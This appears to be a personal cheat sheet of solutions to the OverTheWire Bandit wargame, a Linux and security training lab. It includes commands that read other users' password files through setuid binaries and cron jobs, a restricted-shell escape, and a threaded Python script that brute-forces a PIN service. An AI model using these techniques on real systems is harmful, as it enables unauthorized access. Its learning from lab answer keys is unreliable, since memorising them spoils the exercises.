\<level\>@bandit.labs.overthewire.org -p 2220

### lv0
bandit0

### lv0 -> lv1

### lv1 -> lv2
cat ./-

### lv2 -> lv3
cat ./"--space in filename--"

### lv3 -> lv4
ls -a

### lv4 -> lv5
file ./*

### lv5 -> lv6
du: measure in block

```
find . -type f -size 1033c ! -executable
                         ^-- c suffix: byte. Without c: block (512 byte/block)
```

find . -type f -size 1033c ! -executable -exec file {} +

`find` calls `file` on each result. `{}` is the place holder, `+` to batch file together

### lv6 -> lv7
find . -type f -user bandit7 -group bandit6 -size 33c 2>/dev/null

### lv7 -> lv8
grep millionth data.txt

### lv8 -> lv9
sort data.txt | uniq -u

### lv9 -> lv10
strings data.txt | grep '==='

### lv10 -> lv11
base64 -d data.txt

### lv11 -> lv12
cat data.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'

### lv12 -> lv13
file data2.txt (use `file` throughout to see what tools to use)

```
xxd -r data.txt > data2.txt
mv data2.txt data2.gz
gz -d data2.gz
mv data2 data2.bz2
bzip2 -d data2.bz2
...
tar -xf data2.tar
...
```

### lv13 -> lv14
scp -P 2220 bandit13@bandit:/home/bandit13/sshkey.private .

chmod 600 sshkey.private

ssh -i sshkey.private bandit14@bandit -p 2220

### lv14 -> lv15
echo <previous pass> | nc localhost 30000

### lv15 -> lv16
echo <previous pass> | ncat --ssl localhost 30001

### lv16 -> lv17
echo <previous pass> | ncat --ssl localhost 31790

### lv17 -> lv18
diff passwords.old passwords.new

### lv18 -> lv19
ssh bandit18@bandit -p 2220 'cat readme'

### lv19 -> lv20
./bandit20-do cat /etc/bandit_pass/bandit20

### lv20 -> lv21
ssh session 1: echo <previous-pass> | nc -l <random-port>

ssh session 2: ./suconnect <same-random-port>

### lv21 -> lv22
```
cd /etc/cron.d
ls -l
cat cronjob_bandit22
cat /usr/bin/cronjob_bandit22.sh
```

### lv22 -> lv23
Same but above: but script run as uid of owner

### lv23 -> lv24
```
cat > /tmp/3372.sh << 'EOF'
###!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/3372.txt
chmod 644 /tmp/3372.txt
EOF

chmod +x /tmp/3372.sh

cp /tmp/3372.sh /var/spool/bandit24/foo/3372.sh

cat /tmp/3372.txt
```

### lv24 -> lv25
use below python for multi threading bruteforce:

```
import socket
import threading
import queue

HOST = "localhost"
PORT = 30002
PASSWORD = "<password_bandit24>"
NUM_WORKERS = 100
RANGE_SIZE = 10_000 // NUM_WORKERS


def try_pincode(pincode: str) -> str:
    with socket.create_connection((HOST, PORT), timeout=2) as sock:
        sock.settimeout(2)
        sock.sendall(f"{PASSWORD} {pincode}\n".encode())
        chunks = []
        try:
            while True:
                data = sock.recv(4096)
                if not data:
                    break
                chunks.append(data)
        except socket.timeout:
            pass
        return b"".join(chunks).decode(errors="replace")


def worker(start: int, end: int, found_event: threading.Event, result_queue: queue.Queue):
    for i in range(start, end):
        if found_event.is_set():
            return

        pincode = f"{i:04d}"
        try:
            response = try_pincode(pincode)
        except (ConnectionRefusedError, socket.timeout, OSError):
            continue

        if "wrong" not in response.lower():
            found_event.set()
            result_queue.put((pincode, response))
            return


def main():
    found_event = threading.Event()
    result_queue = queue.Queue()

    threads = []
    for w in range(NUM_WORKERS):
        start = w * RANGE_SIZE
        end = start + RANGE_SIZE
        t = threading.Thread(target=worker, args=(start, end, found_event, result_queue))
        threads.append(t)
        t.start()

    for t in threads:
        t.join()

    if not result_queue.empty():
        pincode, response = result_queue.get()
        print(f"FOUND pincode {pincode}")
        print(response)
    else:
        print("No pincode found in 0000-9999")


if __name__ == "__main__":
    main()
```

### lv25 -> lv26
OMG this is nuts

Problem:
- login shell for bandit is a bin call `showtext`, it's a script that run `more <file>`
- more scroll through file, `exit 0`, logout of shell

Workaround:
- Make the terminal tiny (so that more is still in scrolling)
- press `v` to enter vi mode
- :set shell=/bin/bash
- :shell

### lv26 -> lv27
cat /etc/bandit_pass/bandit27

### lv27 -> lv28
git clone and add `port`

### lv28 -> lv29
check git log and restore/revert

### lv29 -> lv30
git logs + git diff

### lv30 -> lv31
Whathehellbro: git tag

### lv31 -> lv32
usual git push

### lv32 -> lv33
$0 -> bash
